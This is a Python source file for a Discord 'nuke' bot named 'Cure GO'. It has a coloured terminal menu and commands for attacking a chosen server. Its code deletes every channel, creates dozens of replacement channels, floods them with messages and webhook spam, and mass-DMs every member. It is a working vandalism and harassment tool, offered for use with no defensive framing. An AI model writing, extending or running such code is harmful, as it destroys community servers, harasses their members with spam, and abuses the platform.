import discord
from discord.ext import commands
import asyncio
import os
import sys
from datetime import datetime, timezone
import json
import random
import ctypes
import time
import shutil
from bot_api import BotAPIServer

# Set console title (Windows only)
if os.name == 'nt':
    ctypes.windll.kernel32.SetConsoleTitleW(".Cure GO/")

WHITE = '\033[97m'
BOLD = '\033[1m'
RESET = '\033[0m'
DIM = '\033[2m'
BLUE = '\033[94m'
CYAN = '\033[96m'
GREEN = '\033[92m'
RED = '\033[91m'

def gradient_text(text, start_color, end_color):
    result = ""
    for i, char in enumerate(text):
        if char == ' ':
            result += char
            continue
        progress = i / len(text) if len(text) > 0 else 0
        r = int(start_color[0] + (end_color[0] - start_color[0]) * progress)
        g = int(start_color[1] + (end_color[1] - start_color[1]) * progress)
        b = int(start_color[2] + (end_color[2] - start_color[2]) * progress)
        result += f"\033[38;2;{r};{g};{b}m{char}"
    return result + RESET

def gradient_print(text, start_color, end_color, center=False):
    if center:
        text = text.center(70)
    result = ""
    for i, char in enumerate(text):
        progress = i / len(text) if len(text) > 0 else 0
        r = int(start_color[0] + (end_color[0] - start_color[0]) * progress)
        g = int(start_color[1] + (end_color[1] - start_color[1]) * progress)
        b = int(start_color[2] + (end_color[2] - start_color[2]) * progress)
        result += f"\033[38;2;{r};{g};{b}m{char}"
    print(result + RESET)

PURPLE_START = (200, 100, 255)
PURPLE_END = (80, 40, 200)
BLUE_START = (100, 150, 255)
BLUE_END = (50, 80, 200)
WHITE_START = (255, 255, 255)
WHITE_END = (200, 150, 255)
GREEN_START = (100, 255, 150)
GREEN_END = (50, 200, 100)
CYAN_START = (100, 255, 255)
CYAN_END = (50, 200, 200)
PINK_START = (255, 100, 200)
PINK_END = (200, 50, 150)
ORANGE_START = (255, 200, 100)
ORANGE_END = (200, 150, 50)
FERN_START = (200, 100, 255)
FERN_END = (80, 40, 200)

ASCII_ART = r"""
   ██████╗██╗   ██╗██████╗ ███████╗     ██████╗  ██████╗ 
  ██╔════╝██║   ██║██╔══██╗██╔════╝    ██╔════╝ ██╔═══██╗
  ██║     ██║   ██║██████╔╝█████╗      ██║  ███╗██║   ██║
  ██║     ██║   ██║██╔══██╗██╔══╝      ██║   ██║██║   ██║
  ╚██████╗╚██████╔╝██║  ██║███████╗    ╚██████╔╝╚██████╔╝
   ╚═════╝ ╚═════╝ ╚═╝  ╚═╝╚══════╝     ╚═════╝  ╚═════╝ 
"""

def print_art():
    os.system('cls' if os.name == 'nt' else 'clear')
    
    lines = ASCII_ART.split('\n')
    for line in lines:
        gradient_print(line, PURPLE_START, PURPLE_END, center=True)
    
    print()
    gradient_print("~" * 70, PURPLE_START, PURPLE_END, center=True)
    print()
    gradient_print("CURE GO", WHITE_START, PURPLE_END, center=True)
    print()
    gradient_print("~" * 70, PURPLE_START, PURPLE_END, center=True)
    print(RESET)

def print_commands():
    print(f"""
{gradient_text('COMMANDS', WHITE_START, PURPLE_END)}
{gradient_text('────────────────────────────────────────────────────', PURPLE_START, PURPLE_END)}
  {gradient_text('•', PINK_START, PINK_END)} {gradient_text('target', CYAN_START, CYAN_END)} {gradient_text('<name>           - Set target server by name', WHITE_START, WHITE_END)}
  {gradient_text('•', PINK_START, PINK_END)} {gradient_text('targetid', CYAN_START, CYAN_END)} {gradient_text('<id>          - Set target server by ID', WHITE_START, WHITE_END)}
  {gradient_text('•', PINK_START, PINK_END)} {gradient_text('nuke', CYAN_START, CYAN_END)} {gradient_text('[count] [name] [text] - Full nuke operation', WHITE_START, WHITE_END)}
  {gradient_text('•', PINK_START, PINK_END)} {gradient_text('spam', CYAN_START, CYAN_END)} {gradient_text('[count] [name] [text] - Create and spam channels', WHITE_START, WHITE_END)}
  {gradient_text('•', PINK_START, PINK_END)} {gradient_text('spamall', CYAN_START, CYAN_END)} {gradient_text('[count] [text] - Spam ALL existing channels', WHITE_START, WHITE_END)}
  {gradient_text('•', PINK_START, PINK_END)} {gradient_text('delch', CYAN_START, CYAN_END)} {gradient_text('                      - Delete all channels', WHITE_START, WHITE_END)}
  {gradient_text('•', PINK_START, PINK_END)} {gradient_text('stop', CYAN_START, CYAN_END)} {gradient_text('                       - Stop all spam activity', WHITE_START, WHITE_END)}
  {gradient_text('•', PINK_START, PINK_END)} {gradient_text('webhook', CYAN_START, CYAN_END)} {gradient_text('<id> [msg]     - Webhook flood', WHITE_START, WHITE_END)}
  {gradient_text('•', PINK_START, PINK_END)} {gradient_text('pm', CYAN_START, CYAN_END)} {gradient_text('<message>         - DM all members', WHITE_START, WHITE_END)}
  {gradient_text('•', PINK_START, PINK_END)} {gradient_text('servers', CYAN_START, CYAN_END)} {gradient_text('                    - List bot\'s servers', WHITE_START, WHITE_END)}
  {gradient_text('•', PINK_START, PINK_END)} {gradient_text('status', CYAN_START, CYAN_END)} {gradient_text('                     - Show current status', WHITE_START, WHITE_END)}
  {gradient_text('•', PINK_START, PINK_END)} {gradient_text('logs', CYAN_START, CYAN_END)} {gradient_text('                       - Show recent logs', WHITE_START, WHITE_END)}
  {gradient_text('•', PINK_START, PINK_END)} {gradient_text('clear', CYAN_START, CYAN_END)} {gradient_text('                      - Clear all logs', WHITE_START, WHITE_END)}
  {gradient_text('•', PINK_START, PINK_END)} {gradient_text('help', CYAN_START, CYAN_END)} {gradient_text('                       - Show this menu', WHITE_START, WHITE_END)}
  {gradient_text('•', PINK_START, PINK_END)} {gradient_text('exit', CYAN_START, CYAN_END)} {gradient_text('                       - Exit the CLI', WHITE_START, WHITE_END)}
{gradient_text('────────────────────────────────────────────────────', PURPLE_START, PURPLE_END)}
""")

def print_gradient_input(prompt, start_color, end_color):
    result = ""
    for i, char in enumerate(prompt):
        progress = i / len(prompt) if len(prompt) > 0 else 0
        r = int(start_color[0] + (end_color[0] - start_color[0]) * progress)
        g = int(start_color[1] + (end_color[1] - start_color[1]) * progress)
        b = int(start_color[2] + (end_color[2] - start_color[2]) * progress)
        result += f"\033[38;2;{r};{g};{b}m{char}"
    return input(result + RESET)

def print_token_info(token):
    masked = token[:15] + "..." + token[-5:] if len(token) > 25 else token
    print(f"\n  {gradient_text('•', PINK_START, PINK_END)} {gradient_text('Token:', WHITE_START, WHITE_END)} {gradient_text(masked, WHITE_START, WHITE_END)}")
    print()

def print_bot_ready(bot):
    os.system('cls' if os.name == 'nt' else 'clear')
    print_art()
    
    print(f"""
  {gradient_text('•', PINK_START, PINK_END)} {gradient_text('Status:', WHITE_START, WHITE_END)} {gradient_text('Online', GREEN_START, GREEN_END)}
  {gradient_text('•', PINK_START, PINK_END)} {gradient_text('Bot:', WHITE_START, WHITE_END)} {gradient_text(str(bot.user), WHITE_START, WHITE_END)}
  {gradient_text('•', PINK_START, PINK_END)} {gradient_text('ID:', WHITE_START, WHITE_END)} {gradient_text(str(bot.user.id), WHITE_START, WHITE_END)}
  {gradient_text('•', PINK_START, PINK_END)} {gradient_text('Servers:', WHITE_START, WHITE_END)} {gradient_text(str(len(bot.guilds)), WHITE_START, WHITE_END)}
  {gradient_text('•', PINK_START, PINK_END)} {gradient_text('Prefix:', WHITE_START, WHITE_END)} {gradient_text('?', WHITE_START, WHITE_END)}
""")
    print(f"\n  {gradient_text('•', PINK_START, PINK_END)} {gradient_text("Type 'help' for commands or 'exit' to quit", CYAN_START, CYAN_END)}")
    print()

def load_saved_token():
    token_file = "token_save.txt"
    if os.path.exists(token_file):
        try:
            with open(token_file, "r", encoding="utf-8") as f:
                return f.read().strip()
        except:
            return None
    return None

def save_token(token):
    with open("token_save.txt", "w", encoding="utf-8") as f:
        f.write(token)

print_art()

# Try to get token from environment variable first (for Render)
token = os.environ.get("DISCORD_TOKEN")

if token:
    # Running on Render or with environment variable
    print(f"  {gradient_text('•', PINK_START, PINK_END)} {gradient_text('Loading token from environment...', CYAN_START, CYAN_END)}")
else:
    # Local development - try saved token or interactive input
    saved_token = load_saved_token()

    if saved_token:
        print_token_info(saved_token)
        print(f"  {gradient_text('•', PINK_START, PINK_END)} {gradient_text('Auto-loading saved token...', CYAN_START, CYAN_END)}")
        token = saved_token
        time.sleep(1)
    else:
        # Only prompt for input if we have a terminal (not on Render)
        if sys.stdin and sys.stdin.isatty():
            print(f"\n  {gradient_text('•', PINK_START, PINK_END)} {gradient_text('[1]', CYAN_START, CYAN_END)} {gradient_text('Enter Token', WHITE_START, WHITE_END)}")
            print(f"  {gradient_text('•', PINK_START, PINK_END)} {gradient_text('[2]', CYAN_START, CYAN_END)} {gradient_text('Exit', WHITE_START, WHITE_END)}")
            print()
            choice = print_gradient_input(f"\n  • cure ", FERN_START, FERN_END).strip()
            
            if choice == "1" or choice == "":
                token = print_gradient_input(f"\n  • cure enter token: ", FERN_START, FERN_END).strip()
                if token:
                    save_token(token)
                    print(f"\n  {gradient_text('•', PINK_START, PINK_END)} {gradient_text('Token saved', GREEN_START, GREEN_END)}")
                    time.sleep(0.5)
            else:
                print(f"\n  {gradient_text('•', PINK_START, PINK_END)} {gradient_text('Exiting', WHITE_START, WHITE_END)}")
                sys.exit(0)
        else:
            # No terminal and no token - this is an error
            print("ERROR: No DISCORD_TOKEN environment variable set and no terminal for input")
            sys.exit(1)

if not token:
    print(f"\n  {gradient_text('•', PINK_START, PINK_END)} {gradient_text('Token required - exiting', WHITE_START, WHITE_END)}")
    sys.exit(1)

PREFIX = "?"
intents = discord.Intents.all()

class CLI:
    def __init__(self, bot, api_server=None):
        self.bot = bot
        self.api_server = api_server
        self.target_guild = None
        self.spam_active = False
        self.spam_message = ""
        self.spam_tasks = []
        self.webhook_tasks = []
        self.nuke_logs = []
        self.running = True

    async def spam_loop(self, channel):
        while self.spam_active:
            try:
                await channel.send(self.spam_message)
                if self.api_server:
                    self.api_server.increment_stat("messages_sent")
            except:
                if self.api_server:
                    self.api_server.increment_stat("errors")
            await asyncio.sleep(0.3)

    async def webhook_spam_loop(self, channel, msg):
        try:
            webhook_names = ["304123", str(random.randint(100000, 999999)), str(random.randint(100000, 999999))]
            webhooks = []
            
            for name in webhook_names:
                try:
                    wh = await channel.create_webhook(name=name)
                    webhooks.append(wh)
                    if self.api_server:
                        self.api_server.increment_stat("webhooks_created")
                except:
                    if self.api_server:
                        self.api_server.increment_stat("errors")
            
            for wh in webhooks:
                for _ in range(50):
                    if not self.spam_active:
                        break
                    try:
                        await wh.send(msg, username="304123", avatar_url="https://i.pinimg.com/736x/3f/cf/87/3fcf87caad3f2aa78118cc2f848c9143.jpg")
                        if self.api_server:
                            self.api_server.increment_stat("messages_sent")
                    except:
                        if self.api_server:
                            self.api_server.increment_stat("errors")
                    await asyncio.sleep(0.2)
        except:
            if self.api_server:
                self.api_server.increment_stat("errors")

    def print_output(self, text, start_color, end_color):
        result = ""
        for i, char in enumerate(text):
            progress = i / len(text) if len(text) > 0 else 0
            r = int(start_color[0] + (end_color[0] - start_color[0]) * progress)
            g = int(start_color[1] + (end_color[1] - start_color[1]) * progress)
            b = int(start_color[2] + (end_color[2] - start_color[2]) * progress)
            result += f"\033[38;2;{r};{g};{b}m{char}"
        print(result + RESET)

    async def execute_command(self, command_parts):
        if not command_parts:
            return
        
        cmd = command_parts[0].lower()
        args = command_parts[1:] if len(command_parts) > 1 else []

        if cmd == "help":
            print_commands()
            return

        if cmd == "exit":
            self.running = False
            self.print_output("  • Exiting...", WHITE_START, WHITE_END)
            await self.bot.close()
            return

        if cmd == "servers":
            if not self.bot.guilds:
                self.print_output("  • No servers found", WHITE_START, WHITE_END)
                return
            self.print_output(f"  • Servers ({len(self.bot.guilds)}):", WHITE_START, WHITE_END)
            for i, g in enumerate(self.bot.guilds):
                self.print_output(f"    {i+1}. {g.name} (ID: {g.id})", WHITE_START, WHITE_END)
            return

        if cmd == "status":
            if self.target_guild:
                self.print_output(f"  • Target: {self.target_guild.name} ({self.target_guild.id})", WHITE_START, WHITE_END)
                self.print_output(f"  • Spam: {self.spam_active}", WHITE_START, WHITE_END)
                self.print_output(f"  • Channels: {len(self.target_guild.channels)}", WHITE_START, WHITE_END)
            else:
                self.print_output("  • No target set", WHITE_START, WHITE_END)
            return

        if cmd == "target":
            if not args:
                self.print_output("  • Usage: target <server name>", CYAN_START, CYAN_END)
                return
            name = " ".join(args)
            for g in self.bot.guilds:
                if name.lower() in g.name.lower():
                    self.target_guild = g
                    self.print_output(f"  • Target set: {g.name} (ID: {g.id})", GREEN_START, GREEN_END)
                    return
            self.print_output("  • Server not found", WHITE_START, WHITE_END)
            return

        if cmd == "targetid":
            if not args:
                self.print_output("  • Usage: targetid <server id>", CYAN_START, CYAN_END)
                return
            try:
                guild_id = int(args[0])
                for g in self.bot.guilds:
                    if g.id == guild_id:
                        self.target_guild = g
                        self.print_output(f"  • Target set: {g.name} (ID: {g.id})", GREEN_START, GREEN_END)
                        return
                self.print_output("  • Server not found", WHITE_START, WHITE_END)
            except ValueError:
                self.print_output("  • Invalid ID format", WHITE_START, WHITE_END)
            return

        if cmd == "nuke":
            if not self.target_guild:
                self.print_output("  • Set target first using 'target' or 'targetid'", CYAN_START, CYAN_END)
                return
            count = int(args[0]) if args and args[0].isdigit() else 50
            name = args[1] if len(args) > 1 else "nuked"
            text = " ".join(args[2:]) if len(args) > 2 else "DESTROYED"
            
            if self.api_server:
                self.api_server.set_operation(f"nuke ({self.target_guild.name})")
            
            self.print_output(f"  • NUKING {self.target_guild.name}...", WHITE_START, WHITE_END)
            
            self.spam_active = False
            for task in self.spam_tasks + self.webhook_tasks:
                try:
                    task.cancel()
                except:
                    pass
            self.spam_tasks.clear()
            self.webhook_tasks.clear()

            deleted = 0
            for ch in self.target_guild.channels:
                try:
                    await ch.delete()
                    deleted += 1
                    if self.api_server:
                        self.api_server.increment_stat("channels_deleted")
                except:
                    if self.api_server:
                        self.api_server.increment_stat("errors")

            self.spam_active = True
            self.spam_message = text

            for i in range(count):
                try:
                    new_ch = await self.target_guild.create_text_channel(name)
                    if self.api_server:
                        self.api_server.increment_stat("channels_created")
                    task1 = asyncio.create_task(self.spam_loop(new_ch))
                    task2 = asyncio.create_task(self.webhook_spam_loop(new_ch, text))
                    self.spam_tasks.append(task1)
                    self.webhook_tasks.append(task2)
                except:
                    if self.api_server:
                        self.api_server.increment_stat("errors")

            # Log the operation
            log_entry = {
                "time": datetime.utcnow().isoformat(),
                "guild_name": self.target_guild.name,
                "guild_id": str(self.target_guild.id),
                "action": f"nuke (created: {count}, deleted: {deleted})"
            }
            self.nuke_logs.append(log_entry)
            
            self.print_output(f"  • NUKE COMPLETE: {count} channels created, {deleted} deleted", GREEN_START, GREEN_END)
            
            if self.api_server:
                self.api_server.set_operation("idle")
            return

        if cmd == "spamall":
            if not self.target_guild:
                self.print_output("  • Set target first using 'target' or 'targetid'", CYAN_START, CYAN_END)
                return
            count = int(args[0]) if args and args[0].isdigit() else 10
            text = " ".join(args[1:]) if len(args) > 1 else "SPAM"
            
            self.print_output(f"  • Spamming all channels in {self.target_guild.name}...", WHITE_START, WHITE_END)
            
            self.spam_active = False
            for task in self.spam_tasks + self.webhook_tasks:
                try:
                    task.cancel()
                except:
                    pass
            self.spam_tasks.clear()
            self.webhook_tasks.clear()

            self.spam_active = True
            self.spam_message = text

            channels = [ch for ch in self.target_guild.channels if isinstance(ch, discord.TextChannel)]
            
            if not channels:
                self.print_output("  • No text channels found", WHITE_START, WHITE_END)
                return

            for ch in channels:
                try:
                    task1 = asyncio.create_task(self.spam_loop(ch))
                    task2 = asyncio.create_task(self.webhook_spam_loop(ch, text))
                    self.spam_tasks.append(task1)
                    self.webhook_tasks.append(task2)
                except:
                    pass

            self.print_output(f"  • Spamming {len(channels)} channels", GREEN_START, GREEN_END)
            return

        if cmd == "spam":
            if not self.target_guild:
                self.print_output("  • Set target first using 'target' or 'targetid'", CYAN_START, CYAN_END)
                return
            count = int(args[0]) if args and args[0].isdigit() else 30
            name = args[1] if len(args) > 1 else "spam"
            text = " ".join(args[2:]) if len(args) > 2 else "SPAM"
            
            self.spam_active = True
            self.spam_message = text

            for i in range(count):
                try:
                    ch = await self.target_guild.create_text_channel(name)
                    task = asyncio.create_task(self.spam_loop(ch))
                    self.spam_tasks.append(task)
                except:
                    pass

            self.print_output(f"  • Spamming {count} channels", GREEN_START, GREEN_END)
            return

        if cmd == "delch":
            if not self.target_guild:
                self.print_output("  • Set target first using 'target' or 'targetid'", CYAN_START, CYAN_END)
                return
            
            if self.api_server:
                self.api_server.set_operation(f"delch ({self.target_guild.name})")
            
            self.spam_active = False
            deleted = 0

            for ch in self.target_guild.channels:
                try:
                    await ch.delete()
                    deleted += 1
                    if self.api_server:
                        self.api_server.increment_stat("channels_deleted")
                except:
                    if self.api_server:
                        self.api_server.increment_stat("errors")

            self.print_output(f"  • Deleted {deleted} channels", GREEN_START, GREEN_END)
            
            if self.api_server:
                self.api_server.set_operation("idle")
            return

        if cmd == "stop":
            self.spam_active = False
            for task in self.spam_tasks + self.webhook_tasks:
                try:
                    task.cancel()
                except:
                    pass
            self.spam_tasks.clear()
            self.webhook_tasks.clear()
            self.print_output("  • Spam stopped", WHITE_START, WHITE_END)
            return

        if cmd == "webhook":
            if not args:
                self.print_output("  • Usage: webhook <channel_id> [message]", CYAN_START, CYAN_END)
                return
            try:
                channel_id = int(args[0])
                msg = " ".join(args[1:]) if len(args) > 1 else "webhook spam"
                
                ch = discord.utils.get(self.target_guild.channels, id=channel_id) if self.target_guild else None
                if not ch:
                    self.print_output("  • Channel not found", WHITE_START, WHITE_END)
                    return

                webhook_names = ["304123", str(random.randint(100000, 999999)), str(random.randint(100000, 999999))]
                webhooks = []
                
                for name in webhook_names:
                    try:
                        wh = await ch.create_webhook(name=name)
                        webhooks.append(wh)
                    except:
                        pass

                for wh in webhooks:
                    for _ in range(30):
                        try:
                            await wh.send(msg, username="304123", avatar_url="https://i.pinimg.com/736x/3f/cf/87/3fcf87caad3f2aa78118cc2f848c9143.jpg")
                        except:
                            pass
                        await asyncio.sleep(0.2)

                self.print_output(f"  • Webhook spam sent with {len(webhooks)} webhooks", GREEN_START, GREEN_END)
            except ValueError:
                self.print_output("  • Invalid channel ID", WHITE_START, WHITE_END)
            return

        if cmd == "pm":
            if not self.target_guild:
                self.print_output("  • Set target first using 'target' or 'targetid'", CYAN_START, CYAN_END)
                return
            msg = " ".join(args) if args else "Hello"
            count = 0
            async for m in self.target_guild.fetch_members(limit=None):
                try:
                    await m.send(msg)
                    count += 1
                except:
                    pass
            self.print_output(f"  • PM sent to {count} members", GREEN_START, GREEN_END)
            return

        if cmd == "logs":
            if not self.nuke_logs:
                self.print_output("  • No logs", WHITE_START, WHITE_END)
                return
            recent = self.nuke_logs[-5:]
            self.print_output("  • Recent logs:", WHITE_START, WHITE_END)
            for l in recent:
                self.print_output(f"    {l['time'][:19]} | {l['guild_name']} | {l['action']}", WHITE_START, WHITE_END)
            return

        if cmd == "clear":
            self.nuke_logs.clear()
            with open("nuke_history.txt", "w", encoding="utf-8") as f:
                f.write("")
            self.print_output("  • Logs cleared", GREEN_START, GREEN_END)
            return

        self.print_output(f"  • Unknown command: {cmd}. Type 'help' for commands", WHITE_START, WHITE_END)

def run_cli():
    async def cli_main():
        bot = commands.Bot(command_prefix=PREFIX, intents=intents, help_command=None)
        
        # Create API server
        cli = CLI(bot)
        api_server = BotAPIServer(cli, bot, port=8080)
        cli.api_server = api_server
        
        @bot.event
        async def on_ready():
            os.system('cls' if os.name == 'nt' else 'clear')
            print_art()
            print_bot_ready(bot)
            await bot.change_presence(activity=discord.Game(name="Ready"))
            
            # Start API server
            await api_server.start()
            
            while cli.running:
                try:
                    command = await asyncio.get_event_loop().run_in_executor(
                        None, 
                        lambda: print_gradient_input(f"\n  • cure ", FERN_START, FERN_END)
                    )
                    if command.strip():
                        await cli.execute_command(command.strip().split())
                except KeyboardInterrupt:
                    print(f"\n  {gradient_text('• Exiting...', WHITE_START, WHITE_END)}")
                    cli.running = False
                    await api_server.stop()
                    await bot.close()
                    break
                except Exception as e:
                    print(f"\n  {gradient_text(f'• Error: {e}', WHITE_START, WHITE_END)}")
        
        try:
            await bot.start(token)
        except discord.LoginFailure:
            print(f"\n  {gradient_text('• Invalid token', WHITE_START, WHITE_END)}")
        except Exception as e:
            print(f"\n  {gradient_text(f'• Error: {e}', WHITE_START, WHITE_END)}")

    asyncio.run(cli_main())

if __name__ == "__main__":
    try:
        run_cli()
    except KeyboardInterrupt:
        print(f"\n  {gradient_text('• System offline', WHITE_START, WHITE_END)}")
